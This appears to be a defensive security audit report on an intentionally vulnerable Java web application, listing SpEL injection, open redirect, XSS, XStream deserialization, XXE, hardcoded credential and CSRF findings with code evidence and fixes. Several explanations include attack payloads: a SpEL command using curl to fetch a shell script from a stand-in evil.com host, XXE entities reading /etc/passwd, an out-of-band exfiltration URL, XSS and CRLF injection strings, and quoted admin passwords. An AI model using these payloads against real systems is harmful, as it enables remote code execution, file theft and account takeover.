## src/main/java/org/joychou/controller/SpEL.java

### [CRITICAL] SpEL Expression Injection leading to Remote Code Execution (vuln1)
- **File**: `src/main/java/org/joychou/controller/SpEL.java:27`
- **CWE**: CWE-917 (Improper Neutralization of Special Elements used in an Expression Language Statement)
- **Evidence**:
```java
public String spel_vuln1(String value) {
    ExpressionParser parser = new SpelExpressionParser();
    return parser.parseExpression(value).getValue().toString();
}
```
- **Explanation**: The attacker-controlled request parameter `value` is parsed and evaluated directly by `SpelExpressionParser` without any sanitization. `parseExpression(String)` with a single argument evaluates against a `StandardEvaluationContext`, which grants full access to the JVM: type references (`T(...)`), constructors, and method invocation. An attacker can send `GET /spel/vuln1?value=T(java.lang.Runtime).getRuntime().exec('curl http://evil.com/shell.sh -o /tmp/s.sh')` (or `new java.lang.ProcessBuilder(...)`), achieving unauthenticated remote code execution on the server. The expression result is also returned in the response, enabling arbitrary data exfiltration (e.g., `T(java.nio.file.Files).readString(...)`).

### [CRITICAL] SpEL Template Injection leading to Remote Code Execution (vuln2)
- **File**: `src/main/java/org/joychou/controller/SpEL.java:37-40`
- **CWE**: CWE-917 (Improper Neutralization of Special Elements used in an Expression Language Statement)
- **Evidence**:
```java
StandardEvaluationContext context = new StandardEvaluationContext();
SpelExpressionParser parser = new SpelExpressionParser();
Expression expression = parser.parseExpression(value, new TemplateParserContext());
Object x = expression.getValue(context);    // trigger vulnerability point
```
- **Explanation**: User-supplied `value` is parsed as a SpEL template and evaluated against an explicitly created `StandardEvaluationContext`, which permits type references and arbitrary method invocation. An attacker sends `GET /spel/vuln2?value=#{T(java.lang.Runtime).getRuntime().exec('calc')}` (URL-encoded) to execute arbitrary operating-system commands with the privileges of the application, resulting in full server compromise. The `TemplateParserContext` only requires wrapping the payload in `#{ }`, which does not impede exploitation.

_No other vulnerabilities found._ (The `spel_sec` endpoint at line 47–54 correctly mitigates this by using `SimpleEvaluationContext.forReadOnlyDataBinding()`, which blocks type references, constructors, and bean references.)

## src/main/java/org/joychou/controller/URLRedirect.java

### [HIGH] Open Redirect via Spring view "redirect:" prefix
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:33`
- **CWE**: CWE-601
- **Evidence**:
```java
@GetMapping("/redirect")
public String redirect(@RequestParam("url") String url) {
    return "redirect:" + url;
}
```
- **Explanation**: The user-supplied `url` parameter is concatenated directly to the Spring `"redirect:"` view name with no validation. A request such as `GET /urlRedirect/redirect?url=http://evil.com` makes Spring issue a 302 redirect to an arbitrary attacker-controlled URL. An attacker can abuse this trusted application endpoint in phishing campaigns (e.g., `https://trusted.com/urlRedirect/redirect?url=https://evil-phish.com`), laundering the redirect through the legitimate domain so victims and email filters trust the link.

### [HIGH] Open Redirect via attacker-controlled Location header
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:45`
- **CWE**: CWE-601
- **Evidence**:
```java
String url = request.getParameter("url");
response.setStatus(HttpServletResponse.SC_MOVED_PERMANENTLY); // 301 redirect
response.setHeader("Location", url);
```
- **Explanation**: The `Location` response header is set directly from the `url` request parameter without any validation. A request like `GET /urlRedirect/setHeader?url=https://evil.com` returns a 301 with `Location: https://evil.com`, redirecting the victim to an arbitrary site. Because it returns 301, browsers and HTTP clients may cache the redirect, extending the impact. Additionally, since the value is written raw into a header, header injection may be possible if the servlet container does not sanitize CRLF characters in the parameter (e.g., `url=%0d%0aX-Injected: foo`), enabling response splitting/cache poisoning.

### [HIGH] Open Redirect via sendRedirect with unvalidated user input
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:56`
- **CWE**: CWE-601
- **Evidence**:
```java
String url = request.getParameter("url");
response.sendRedirect(url); // 302 redirect
```
- **Explanation**: `response.sendRedirect()` is called with the raw `url` request parameter. Any request such as `GET /urlRedirect/sendRedirect?url=//evil.com` or `?url=https://evil.com` produces a 302 redirect to the attacker's site. This can be used for phishing via the trusted domain, and `//evil.com` (protocol-relative) or `javascript:` style values bypass naive "starts with /" checks — though here no check exists at all, so any absolute or scheme-relative URL is accepted.

### [MEDIUM] Server-Side Forward to attacker-controlled path (potential SSRF/bypass primitive)
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:68`
- **CWE**: CWE-601
- **Evidence**:
```java
String url = request.getParameter("url");
RequestDispatcher rd = request.getRequestDispatcher(url);
try {
    rd.forward(request, response);
```
- **Explanation**: Although commented as "safe code", the forward target is fully attacker-controlled. `getRequestDispatcher()` accepts arbitrary application-relative paths, so an attacker can forward the request to any internal endpoint — including authenticated/admin resources or endpoints protected by filters that trust the original request — and have the response rendered back to them. Depending on container behavior, path values such as `//evil.com/` or paths containing `../` can escape the intended directory or, in some servlet container versions, be normalized into a cross-context/external dispatch. This breaks the intended access-control boundary even though it does not cause a client-visible redirect.

## src/main/java/org/joychou/controller/XSS.java

### [HIGH] Reflected XSS via unfiltered query parameter echoed in response
- **File**: `src/main/java/org/joychou/controller/XSS.java:29`
- **CWE**: CWE-79
- **Evidence**:
```java
@RequestMapping("/reflect")
@ResponseBody
public static String reflect(String xss) {
    return xss;
}
```
- **Explanation**: The user-supplied `xss` parameter is returned directly in the HTTP response body without any output encoding. Because the endpoint returns a `String` with `@ResponseBody`, an attacker can craft a URL such as `/xss/reflect?xss=<script>alert(1)</script>` (or use `<img src=x onerror=...>` to bypass contexts where `<script>` is filtered) and have a victim click it. The injected script executes in the context of the application origin, enabling session/cookie theft, credential harvesting, or actions performed on behalf of the victim. The `encode()` helper exists in the same class but is not applied here.

### [HIGH] Stored XSS via attacker-controlled cookie value reflected without encoding
- **File**: `src/main/java/org/joychou/controller/XSS.java:43`
- **CWE**: CWE-79
- **Evidence**:
```java
public String store(String xss, HttpServletResponse response) {
    Cookie cookie = new Cookie("xss", xss);
    response.addCookie(cookie);
    return "Set param into cookie";
}
```
- **Explanation**: The raw user input is stored into the `xss` cookie without validation or encoding. At `/xss/stored/show` (line 57–58) the cookie value is returned verbatim in the response body, so any payload planted in the cookie (e.g., `<script>alert(1)</script>` or an `<img onerror>` handler) executes in the victim's browser when they visit `/xss/stored/show`. Since cookies persist across requests, the payload is "stored" client-side and fires on every subsequent visit until the cookie expires, giving the attacker persistent script execution in the application's origin (session hijacking, on-behalf-of-victim actions). Note also that `new Cookie()` with attacker-controlled values containing illegal characters can throw, but the primary impact is the unencoded echo in `show()`.

## src/main/java/org/joychou/controller/XStreamRce.java

### [CRITICAL] Unsafe XStream deserialization of untrusted XML leading to Remote Code Execution
- **File**: `src/main/java/org/joychou/controller/XStreamRce.java:28`
- **CWE**: CWE-502
- **Evidence**:
```java
String xml = WebUtils.getRequestBody(request);
XStream xstream = new XStream(new DomDriver());
xstream.addPermission(AnyTypePermission.ANY); // This will cause all XStream versions to be affected.
xstream.fromXML(xml);
```
- **Explanation**: The endpoint deserializes attacker-controlled XML from the request body with `AnyTypePermission.ANY`, which disables all of XStream's type restrictions and allows arbitrary class instantiation during deserialization. An attacker can POST a crafted XML payload (e.g., using gadget chains such as `EventHandler`, `ProcessBuilder`-based payloads, or imageio/dynamic-proxy gadgets depending on the classpath) to achieve remote code execution on the server. The comment on line 28 confirms that this explicit permission grant makes all XStream versions vulnerable, so upgrading the library alone (as suggested in the method comment) does not remediate the issue. Impact is full server compromise: arbitrary command execution, file read/write, and lateral movement. The correct fix is to remove `AnyTypePermission.ANY` and use a strict security framework (e.g., `XStream.setupDefaultSecurity` with explicit `allowTypes` whitelisting) or avoid deserializing untrusted XML entirely.

## src/main/java/org/joychou/controller/XXE.java

### [HIGH] XXE in `/xxe/xmlReader/vuln` — SAX XMLReader parses untrusted XML with external entities enabled
- **File**: `src/main/java/org/joychou/controller/XXE.java:53-54`
- **CWE**: CWE-611
- **Evidence**:
```
XMLReader xmlReader = XMLReaderFactory.createXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));  // parse xml
```
- **Explanation**: The raw request body is parsed by a default-configured `XMLReader` with no hardening features set. An attacker can POST a DTD containing an external entity (e.g. `<!ENTITY xxe SYSTEM "file:///etc/passwd">`) to read local files, retrieve `file:///proc/self/environ` for secrets, or perform SSRF against internal services via `http://`/`ftp://` entity URLs. The `/sec` counterpart (line 71-73) shows the correct fix is available but not applied here.

### [HIGH] XXE in `/xxe/SAXBuilder/vuln` — JDOM2 SAXBuilder parses untrusted XML with external entities enabled
- **File**: `src/main/java/org/joychou/controller/XXE.java:92-94`
- **CWE**: CWE-611
- **Evidence**:
```
SAXBuilder builder = new SAXBuilder();
// org.jdom2.Document document
builder.build(new InputSource(new StringReader(body)));  // cause xxe
```
- **Explanation**: `SAXBuilder` is instantiated with default settings, which resolve external general and parameter entities. Attacker-supplied XML with a malicious DTD enables local file disclosure and internal-network SSRF. The secured variant at lines 108-111 demonstrates the missing hardening.

### [HIGH] XXE in `/xxe/SAXReader/vuln` — dom4j SAXReader parses untrusted XML with external entities enabled
- **File**: `src/main/java/org/joychou/controller/XXE.java:129-131`
- **CWE**: CWE-611
- **Evidence**:
```
SAXReader reader = new SAXReader();
// org.dom4j.Document document
reader.read(new InputSource(new StringReader(body))); // cause xxe
```
- **Explanation**: Default `SAXReader` configuration resolves external entities from the attacker-controlled body, allowing arbitrary local file read (`file://`), SSRF to internal hosts, and potential DoS via recursive entity expansion ("billion laughs"). The secured variant at lines 148-150 shows the required feature settings.

### [HIGH] XXE in `/xxe/SAXParser/vuln` — javax SAXParser parses untrusted XML with external entities enabled
- **File**: `src/main/java/org/joychou/controller/XXE.java:166-168`
- **CWE**: CWE-611
- **Evidence**:
```
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser parser = spf.newSAXParser();
parser.parse(new InputSource(new StringReader(body)), new DefaultHandler());  // parse xml
```
- **Explanation**: `SAXParserFactory.newInstance()` is used without `setFeature(...)` hardening, so external general/parameter entities and DTDs are processed. An attacker can exfiltrate local files or scan the internal network by referencing them in entity definitions.

### [HIGH] XXE in `/xxe/Digester/vuln` — Apache Commons Digester parses untrusted XML with external entities enabled
- **File**: `src/main/java/org/joychou/controller/XXE.java:204-205`
- **CWE**: CWE-611
- **Evidence**:
```
Digester digester = new Digester();
digester.parse(new StringReader(body));  // parse xml
```
- **Explanation**: `Digester` wraps a default SAX parser with external entity resolution enabled. Attacker-supplied DTDs/entities in the POST body allow local file disclosure and SSRF. The secured variant at lines 220-222 demonstrates the missing fix.

### [HIGH] XXE with direct response echo in `/xxe/DocumentBuilder/vuln` — parsed entity content is returned to the attacker
- **File**: `src/main/java/org/joychou/controller/XXE.java:239-255`
- **CWE**: CWE-611
- **Evidence**:
```
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
DocumentBuilder db = dbf.newDocumentBuilder();
InputSource is = new InputSource(request.getInputStream());
Document document = db.parse(is);  // parse xml
...
buf.append(String.format("%s: %s\n", node.getNodeName(), node.getTextContent()));
...
return buf.toString();
```
- **Explanation**: A default-configured `DocumentBuilder` parses the raw request stream, and the resolved text content of nodes is returned directly in the HTTP response. This is a non-blind XXE: an attacker sends `<?xml version="1.0"?><!DOCTYPE r [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><r>&xxe;</r>` and reads the file contents straight from the response. Additionally, the raw exception is returned to the client (`return e.toString();`, line 259), leaking internal error details.

### [HIGH] XInclude-based file disclosure in `/xxe/DocumentBuilder/xinclude/vuln`
- **File**: `src/main/java/org/joychou/controller/XXE.java:292-298`
- **CWE**: CWE-611
- **Evidence**:
```
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
dbf.setXIncludeAware(true);   // 支持XInclude
dbf.setNamespaceAware(true);  // 支持XInclude
DocumentBuilder db = dbf.newDocumentBuilder();
...
Document document = db.parse(is);  // parse xml
```
- **Explanation**: XInclude processing is explicitly enabled on a parser handling untrusted input. An attacker can use `<xi:include href="file:///etc/passwd" parse="text"/>` to have local file contents pulled into the document. The resolved node values are logged via `response(rootNodeList)` (line 301/409), enabling blind exfiltration through log-based channels; combined with the enabled external entities this also permits SSRF.

### [HIGH] XXE in `/xxe/XMLReader/vuln` — XMLReader obtained from default SAXParser parses untrusted XML
- **File**: `src/main/java/org/joychou/controller/XXE.java:348-351`
- **CWE**: CWE-611
- **Evidence**:
```
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser saxParser = spf.newSAXParser();
XMLReader xmlReader = saxParser.getXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));
```
- **Explanation**: No hardening features are set on the factory or the derived `XMLReader`, so DTDs and external entities in the attacker-controlled body are resolved, enabling local file read and internal SSRF.

### [HIGH] XXE in `/xxe/DocumentHelper/vuln` — dom4j `DocumentHelper.parseText` on untrusted input
- **File**: `src/main/java/org/joychou/controller/XXE.java:392`
- **CWE**: CWE-611
- **Evidence**:
```
String body = WebUtils.getRequestBody(req);
DocumentHelper.parseText(body); // parse xml
```
- **Explanation**: `DocumentHelper.parseText` uses a shared/default reader that resolves external entities on dom4j versions < 2.1.1 (the in-code comment confirms the fix is only achieved by upgrading to ≥ 2.1.1). Unless the deployed dependency is verified to be ≥ 2.1.1, an attacker can read local files or perform SSRF via a crafted DTD in the POST body.

### [HIGH] XXE via XMLBeam projection in `/xxe/xmlbeam/vuln` (CVE-2018-1259)
- **File**: `src/main/java/org/joychou/controller/XXE.java:419-423`
- **CWE**: CWE-611
- **Evidence**:
```
@PostMapping(value = "/xmlbeam/vuln")
HttpEntity<String> post(@RequestBody UserPayload user) {
    try {
        logger.info(user.toString());
        return ResponseEntity.ok(String.format("hello, %s!", user.getUserName()));
```
- **Explanation**: `@ProjectedPayload` XMLBeam endpoints with Spring Data (CVE-2018-1259) evaluate the request body as XML with external entity resolution enabled. An attacker sends a crafted XML document with a DTD defining an entity over `file:///etc/passwd`; the resolved value is bound to `user.getUserName()` and reflected back in the `"hello, %s!"` response, giving direct in-band local file disclosure and SSRF.

## src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java

### [HIGH] XML External Entity (XXE) in OOXML spreadsheet parsing
- **File**: `src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java:46`
- **CWE**: CWE-611
- **Evidence**:
```java
XSSFWorkbook wb = new XSSFWorkbook(file.getInputStream()); // xxe vuln
```
- **Explanation**: The endpoint accepts an attacker-supplied XLSX file (an OOXML zip archive containing XML parts such as `[Content_Types].xml`) and passes it directly to `XSSFWorkbook`. With the vulnerable POI version in use (per the class comment, poi-ooxml ≤ 3.10), the underlying XML parser is created without disabling external entities or DTDs. An attacker uploads a crafted spreadsheet whose XML parts contain external entity definitions (e.g., `<!ENTITY xxe SYSTEM "file:///etc/passwd">` or an `http://`/`ftp://` URL). When POI parses the document, the entity is resolved, allowing the attacker to read arbitrary local files from the server (exfiltrated through the returned cell contents or via out-of-band channels), perform SSRF against internal services, or cause a denial of service via the "billion laughs" entity expansion.

### [MEDIUM] Denial of Service via malicious OOXML zip bomb
- **File**: `src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java:46`
- **CWE**: CWE-409
- **Evidence**:
```java
XSSFWorkbook wb = new XSSFWorkbook(file.getInputStream()); // xxe vuln
```
- **Explanation**: As noted in the class documentation, POI versions ≤ 3.14 are vulnerable to decompression bombs. The endpoint processes an unauthenticated, unvalidated user-uploaded file with no size limits or zip-entry expansion ratio checks. An attacker uploads a small XLSX containing a highly compressed XML part (or a zip bomb archive) that expands to gigabytes in memory, exhausting heap and CPU and causing a denial of service for the whole application.

## src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java

### [HIGH] XML External Entity (XXE) Injection via malicious XLSX upload
- **File**: `src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java:36`
- **CWE**: CWE-611
- **Evidence**:
```java
@PostMapping("/readxlsx")
public void xllx_streamer_xxe(MultipartFile file) throws IOException {
    StreamingReader.builder().open(file.getInputStream());
}
```
- **Explanation**: An XLSX file is a ZIP archive containing XML parts (e.g., `xl/workbook.xml`, `xl/sharedStrings.xml`). The `com.monitorjbl.xlsx` StreamingReader library versions below 2.1.0 parse these embedded XML files with an XML parser that has external entity resolution enabled and no hardening. An attacker uploads a crafted `.xlsx` whose embedded XML contains an external entity (e.g., `<!ENTITY xxe SYSTEM "file:///etc/passwd">` or an `http://`/`ftp://` URL). When the endpoint parses the file, the XML parser resolves the entity, allowing:
  - **Local File Read / SSRF**: exfiltration of local files or internal network requests (classic OOB XXE via `http://attacker/?data=...`).
  - **DoS**: "billion laughs" entity expansion exhausting memory/CPU.
  
  Impact is direct because the file content is fully attacker-controlled and reaches the vulnerable parser with no validation. The fix (as noted in the code's own comment) is to upgrade `xlsx-streamer` to ≥ 2.1.0, which disables external entity resolution; additionally, validate uploaded file types and reject unexpected XML content.

## src/main/java/org/joychou/security/WebSecurityConfig.java

### [HIGH] Hardcoded plaintext credentials for in-memory accounts
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:112-114`
- **CWE**: CWE-798
- **Evidence**:
```java
auth
        .inMemoryAuthentication()
        .withUser("joychou").password("joychou123").roles("USER").and()
        .withUser("admin").password("admin123").roles("USER", "ADMIN");
```
- **Explanation**: The `admin` and `joychou` account passwords are hardcoded in source code in plaintext (no `PasswordEncoder`, no `{noop}`-style externalized config). Anyone with access to the source code or the compiled artifact (JAR/decompiled classes) obtains valid ADMIN credentials, giving full access to admin-privileged functionality. Passwords should be externalized to a secret store and stored/compared using a strong encoder such as BCrypt.

### [HIGH] Authorization bypass on `/black_path` via regex matcher (CVE-2022-22978 pattern)
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:79`
- **CWE**: CWE-863
- **Evidence**:
```java
// CVE-2022-22978漏洞代码
.regexMatchers("/black_path.*").denyAll()    // 如果正则匹配到/black_path，则forbidden
```
- **Explanation**: The code itself comments that this is the vulnerable pattern of CVE-2022-22978. `RegexRequestMatcher` patterns like `/black_path.*` can be bypassed by injecting a newline character (e.g., requesting `/black_path%0a` or a URL containing `\n` before the `.*` suffix on vulnerable Spring Security versions), causing the `denyAll()` rule not to match while the servlet still routes the request to the protected handler. An unauthenticated attacker can therefore reach the resource that is intended to be forbidden. Fix by upgrading Spring Security and using `antMatchers("/black_path/**").denyAll()` or an anchored regex that tolerates the fix.

### [MEDIUM] CSRF protection disabled by default
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:31-32,53-55`
- **CWE**: CWE-352
- **Evidence**:
```java
@Value("${joychou.security.csrf.enabled}")
private Boolean csrfEnabled = false;
...
if (!csrfEnabled) {
    return false;
}
```
- **Explanation**: The custom `csrfRequestMatcher` returns `false` (no CSRF validation) unless the property `joychou.security.csrf.enabled` is explicitly set to `true` in configuration. With the insecure default, all state-changing requests (POST, etc.) on authenticated sessions are protected only by the CORS policy, which does not stop simple top-level form submissions from any origin. An attacker can host a page that auto-submits a cross-site POST (e.g., profile change, fund transfer) using the victim's session cookie and succeed without a CSRF token. Additionally, restricting CSRF checks to a method whitelist means any state-changing verb not listed in `joychou.security.csrf.method` (e.g., PUT/DELETE) is never validated even when CSRF is enabled.

## src/main/resources/logback-online.xml

_No vulnerabilities found._
